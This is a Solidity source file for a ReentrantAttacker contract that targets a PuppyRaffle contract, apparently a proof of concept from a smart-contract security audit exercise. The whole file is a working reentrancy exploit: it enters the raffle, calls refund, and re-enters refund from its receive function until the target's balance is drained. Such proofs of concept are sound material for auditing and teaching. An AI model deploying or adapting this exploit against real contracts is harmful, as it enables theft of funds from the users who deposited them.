// SPDX-LICENSE-IDENTIFIER: UNLICENSED

pragma solidity ^0.7.6;

import { PuppyRaffle } from './PuppyRaffle.sol';

contract ReentrantAttacker {
    PuppyRaffle target;

    constructor(address _targetAddress) {
        target = PuppyRaffle(_targetAddress);
    }

    function becomePlayer() external {
        address[] memory attacker = new address[](1);
        attacker[0] = address(this);
        target.enterRaffle{value: 1e18}(attacker);
    }

    function fundAttacker() external payable {}

    function attack() external {
        uint256 index = target.getActivePlayerIndex(address(this));
        target.refund(index);
    }

    receive() external payable {
        if(address(target).balance > 0){
            uint256 index = target.getActivePlayerIndex(address(this));
            target.refund(index);
        }
    }
}
